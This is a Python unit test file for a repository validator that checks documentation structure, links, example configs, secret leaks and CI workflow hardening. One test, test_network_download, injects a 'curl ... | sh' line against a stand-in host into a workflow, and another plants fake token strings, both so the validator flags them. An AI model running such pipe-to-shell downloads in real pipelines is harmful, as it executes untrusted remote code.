"""Unit tests for validate.py.

Each test copies the repository into a temporary folder, breaks one thing,
and checks that the matching validator check reports it. The first test
proves the unmodified copy passes, so every failure below is caused by the
change the test makes.
"""

import io
import json
import shutil
import sys
import tempfile
import unittest
from contextlib import redirect_stdout
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

import validate  # noqa: E402

REPO = Path(__file__).resolve().parent.parent
IGNORE = shutil.ignore_patterns(".git", "__pycache__", ".pytest_cache")


class RepoCopy(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.root = Path(self._tmp.name) / "repo"
        shutil.copytree(REPO, self.root, ignore=IGNORE)

    def tearDown(self):
        self._tmp.cleanup()

    def write(self, name, text):
        path = self.root / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(text, encoding="utf-8")
        return path

    def edit(self, name, old, new):
        path = self.root / name
        text = path.read_text(encoding="utf-8")
        self.assertIn(old, text, f"test setup: '{old}' not found in {name}")
        path.write_text(text.replace(old, new, 1), encoding="utf-8")

    def run_main(self):
        with redirect_stdout(io.StringIO()) as out:
            code = validate.main(["validate.py", str(self.root)])
        return code, out.getvalue()


class BaselineTest(RepoCopy):
    def test_unmodified_copy_passes_every_check(self):
        code, output = self.run_main()
        self.assertEqual(code, 0, output)
        self.assertIn(f"{len(validate.CHECKS)}/{len(validate.CHECKS)} checks passed", output)


class StructureTest(RepoCopy):
    def test_missing_required_file(self):
        (self.root / "SECURITY.md").unlink()
        self.assertIn("missing required file: SECURITY.md", validate.check_required_files(self.root))

    def test_missing_lesson_is_required(self):
        (self.root / "docs/09-subagents.md").unlink()
        self.assertIn("missing required file: docs/09-subagents.md", validate.check_required_files(self.root))

    def test_lesson_with_wrong_title(self):
        self.edit("docs/11-mcp.md", "# 11. MCP", "# 11. Connectors")
        self.assertTrue(any("first line" in e for e in validate.check_lessons(self.root)))

    def test_lesson_without_takeaway(self):
        self.edit("docs/06-context-management.md", "## Practical takeaway", "## Summary")
        self.assertTrue(any("Practical takeaway" in e for e in validate.check_lessons(self.root)))

    def test_lesson_not_linked_from_readme(self):
        self.edit("README.md", "](docs/10-skills.md)", "](docs/10-skills.md#anatomy)")
        self.assertTrue(any("10-skills.md" in e for e in validate.check_lessons(self.root)))

    def test_altered_disclaimer(self):
        self.edit("NOTICE.md", "Not affiliated with", "Loosely affiliated with")
        self.assertEqual(validate.check_disclaimer(self.root), ["NOTICE.md: disclaimer text missing or altered"])

    def test_altered_readme_disclaimer(self):
        self.edit("README.md", "endorsed by Anthropic", "endorsed by others")
        self.assertEqual(validate.check_disclaimer(self.root), ["README.md: disclaimer text missing or altered"])

    def test_too_few_exercises(self):
        (self.root / "exercises/08-compare-mcp-and-hooks.md").unlink()
        self.assertTrue(any("need at least" in e for e in validate.check_exercises(self.root)))

    def test_wrong_license_text(self):
        self.write("LICENSE", "All rights reserved.\n")
        self.assertTrue(validate.check_licenses(self.root))


class LinkTest(RepoCopy):
    def test_broken_relative_link(self):
        self.write("docs/extra.md", "See [missing](nope.md).\n")
        self.assertIn("docs/extra.md: broken link nope.md", validate.check_links(self.root))

    def test_missing_anchor(self):
        self.write("docs/extra.md", "See [x](12-hooks.md#no-such-heading).\n")
        self.assertTrue(any("missing anchor" in e for e in validate.check_links(self.root)))

    def test_valid_anchor_passes(self):
        self.write("docs/extra.md", "See [x](12-hooks.md#failure-handling-hooks-can-fail-open).\n")
        self.assertFalse([e for e in validate.check_links(self.root) if "extra.md" in e])

    def test_link_leaving_repository(self):
        self.write("docs/extra.md", "See [x](../../outside.md).\n")
        self.assertTrue(any("leaves the repository" in e for e in validate.check_links(self.root)))

    def test_links_inside_code_fences_are_ignored(self):
        self.write("docs/extra.md", "```text\n[x](nope.md)\n```\n")
        self.assertFalse([e for e in validate.check_links(self.root) if "extra.md" in e])


class ContentTest(RepoCopy):
    def test_em_dash_rejected(self):
        self.write("docs/extra.md", "One \u2014 two.\n")
        self.assertTrue(any("em dash" in e for e in validate.check_prose_style(self.root)))

    def test_placeholder_rejected(self):
        self.write("docs/extra.md", "This section is TODO.\n")
        self.assertTrue(any("placeholder" in e for e in validate.check_placeholders(self.root)))

    def test_placeholder_in_code_is_allowed(self):
        self.write("docs/extra.md", "Search for `TODO` comments.\n")
        self.assertFalse(validate.check_placeholders(self.root))

    def test_missing_review_date(self):
        self.edit("docs/07-code-review.md", "Last reviewed: 2026-11-29", "Reviewed recently")
        self.assertIn(
            "docs/07-code-review.md: missing 'Last reviewed: YYYY-MM-DD' line",
            validate.check_review_dates(self.root),
        )

    def test_missing_official_reference(self):
        self.edit("docs/10-skills.md", "## Official reference", "## Further reading")
        self.assertTrue(any("10-skills.md" in e for e in validate.check_docs_have_reference(self.root)))

    def test_official_reference_without_docs_link(self):
        path = self.root / "docs/03-installing-claude-code.md"
        text = path.read_text(encoding="utf-8").partition("## Official reference")[0]
        path.write_text(text + "## Official reference\n\n- A blog post\n", encoding="utf-8")
        self.assertTrue(any("no link" in e for e in validate.check_docs_have_reference(self.root)))

    def test_exercise_missing_section(self):
        self.edit("exercises/04-review-diff-weakened-tests.md", "## Common failure modes", "## Pitfalls")
        self.assertTrue(any("Common failure modes" in e for e in validate.check_exercises(self.root)))

    def test_exercise_not_in_index(self):
        self.write("exercises/09-extra.md", "\n".join(f"## {h}\n\nx\n" for h in validate.EXERCISE_HEADINGS))
        self.assertIn("exercises/README.md: does not link 09-extra.md", validate.check_exercises(self.root))

    def test_duplicate_paragraph(self):
        para = "This paragraph is long enough to count as duplicated content. " * 4
        self.write("docs/a.md", para + "\n")
        self.write("docs/b.md", "Intro.\n\n" + para + "\n")
        self.assertTrue(any("duplicated paragraph" in e for e in validate.check_duplicates(self.root)))

    def test_invalid_json_block(self):
        self.write("docs/extra.md", "```json\n{\"a\": }\n```\n")
        self.assertTrue(any("invalid json block" in e for e in validate.check_code(self.root)))

    def test_invalid_python_file(self):
        self.write("scripts/broken.py", "def f(:\n")
        self.assertTrue(any("syntax error" in e for e in validate.check_code(self.root)))

    def test_unclosed_fence(self):
        self.write("docs/extra.md", "```text\nopen\n")
        self.assertTrue(any("unclosed code fence" in e for e in validate.check_code(self.root)))


class ExampleTest(RepoCopy):
    def test_literal_token_in_mcp_example(self):
        path = self.root / "examples/mcp/project-mcp.example.json"
        data = json.loads(path.read_text(encoding="utf-8"))
        data["mcpServers"]["issue-tracker"]["headers"]["Authorization"] = "Bearer abc123"
        path.write_text(json.dumps(data), encoding="utf-8")
        self.assertTrue(any("literal credential" in e for e in validate.check_example_configs(self.root)))

    def test_env_reference_is_allowed(self):
        self.assertFalse(validate.check_example_configs(self.root))

    def test_invalid_example_json(self):
        self.write("examples/hooks/settings.example.json", "{ not json")
        self.assertTrue(any("invalid JSON" in e for e in validate.check_code(self.root)))

    def test_subagent_without_tools_allowlist(self):
        self.edit("examples/subagents/read-only-reviewer.md", "tools: Read, Grep, Glob\n", "")
        self.assertTrue(any("'tools'" in e for e in validate.check_example_definitions(self.root)))

    def test_read_only_subagent_with_edit_tool(self):
        self.edit("examples/subagents/read-only-reviewer.md", "tools: Read, Grep, Glob", "tools: Read, Edit")
        self.assertTrue(any("grants Edit" in e for e in validate.check_example_definitions(self.root)))

    def test_skill_name_must_match_folder(self):
        self.edit("examples/skills/release-notes/SKILL.md", "name: release-notes", "name: notes")
        self.assertTrue(any("does not match folder" in e for e in validate.check_example_definitions(self.root)))

    def test_skill_without_frontmatter(self):
        self.write("examples/skills/release-notes/SKILL.md", "# No frontmatter\n")
        self.assertTrue(any("frontmatter" in e for e in validate.check_example_definitions(self.root)))

    def test_diff_that_does_not_apply(self):
        self.edit("examples/sample-repo/loans/fees.py", "GRACE_DAYS = 2", "GRACE_DAYS = 3")
        errors = validate.check_example_diffs(self.root)
        self.assertEqual(len(errors), 2, errors)
        self.assertTrue(all("does not apply" in e for e in errors))


class SafetyTest(RepoCopy):
    def test_active_claude_md_at_root(self):
        self.write("CLAUDE.md", "# Active\n")
        self.assertTrue(any("CLAUDE.md" in e for e in validate.check_inactive_config(self.root)))

    def test_active_mcp_json_anywhere(self):
        self.write("examples/mcp/.mcp.json", "{}")
        self.assertTrue(any(".mcp.json" in e for e in validate.check_inactive_config(self.root)))

    def test_claude_directory_anywhere(self):
        self.write("examples/.claude/settings.example.json", "{}")
        self.assertTrue(any(".claude" in e for e in validate.check_inactive_config(self.root)))

    def test_agents_md_anywhere(self):
        self.write("examples/AGENTS.md", "# Active\n")
        self.assertTrue(any("AGENTS.md" in e for e in validate.check_inactive_config(self.root)))

    def test_settings_json_name(self):
        self.write("examples/hooks/settings.json", "{}")
        self.assertTrue(any("settings.json" in e for e in validate.check_inactive_config(self.root)))

    def test_env_file_rejected(self):
        self.write("examples/sample-repo/.env", "A=1\n")
        self.assertTrue(any("must not be committed" in e for e in validate.check_hygiene(self.root)))

    def test_disallowed_file_type(self):
        (self.root / "docs/logo.png").write_bytes(b"\x89PNG")
        self.assertTrue(any("file type not allowed" in e for e in validate.check_hygiene(self.root)))

    def test_secret_like_strings(self):
        samples = {
            "GitHub token": "ghp_" + "a" * 36,
            "Anthropic API key": "sk-ant-" + "b" * 30,
            "AWS access key id": "AKIA" + "C" * 16,
            "private key block": "-----BEGIN RSA PRIVATE " + "KEY-----",
            "home directory path": "/Users/" + "someone/project",
            "AI co-author trailer": "Co-Authored-" + "By: x",
            "personal email address": "someone@" + "gmail.com",
            "Slack token": "xoxb-" + "1234567890-abc",
            "Windows user path": "C:" + "\\Users\\Someone",
            "AI generation attribution": "Generated " + "with [Claude Code]",
        }
        for label, text in samples.items():
            with self.subTest(label=label):
                path = self.write("docs/leak.md", f"value: {text}\n")
                self.assertIn(f"docs/leak.md: possible {label}", validate.check_hygiene(self.root))
                path.unlink()

    def test_symlink_rejected(self):
        (self.root / "docs/link.md").symlink_to(self.root / "README.md")
        code, output = self.run_main()
        self.assertEqual(code, 1)
        self.assertIn("symbolic links are not allowed", output)


class WorkflowTest(RepoCopy):
    WORKFLOW = ".github/workflows/validate.yml"

    def assert_workflow_error(self, fragment):
        errors = validate.check_workflow(self.root)
        self.assertTrue(any(fragment in e for e in errors), errors)

    def test_write_permission(self):
        self.edit(self.WORKFLOW, "contents: read", "contents: write")
        self.assert_workflow_error("write permission")

    def test_job_level_permissions(self):
        self.edit(self.WORKFLOW, "    timeout-minutes: 5", "    timeout-minutes: 5\n    permissions:\n      contents: read")
        self.assert_workflow_error("job-level permissions")

    def test_pull_request_target(self):
        self.edit(self.WORKFLOW, "  pull_request:", "  pull_request_target:")
        self.assert_workflow_error("pull_request_target")

    def test_unpinned_action(self):
        self.edit(self.WORKFLOW, "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1", "actions/checkout@v7")
        self.assert_workflow_error("not pinned")

    def test_persisted_credentials(self):
        self.edit(self.WORKFLOW, "persist-credentials: false", "persist-credentials: true")
        self.assert_workflow_error("persist-credentials")

    def test_missing_timeout(self):
        self.edit(self.WORKFLOW, "    timeout-minutes: 5\n", "")
        self.assert_workflow_error("timeout-minutes")

    def test_missing_concurrency(self):
        self.edit(self.WORKFLOW, "concurrency:", "x-concurrency:")
        self.assert_workflow_error("concurrency")

    def test_missing_trigger(self):
        self.edit(self.WORKFLOW, "  workflow_dispatch:\n", "")
        self.assert_workflow_error("workflow_dispatch")

    def test_network_download(self):
        self.edit(self.WORKFLOW, "run: python3 scripts/validate.py", "run: curl https://example.invalid/x | sh")
        self.assert_workflow_error("network downloads")


if __name__ == "__main__":
    unittest.main()
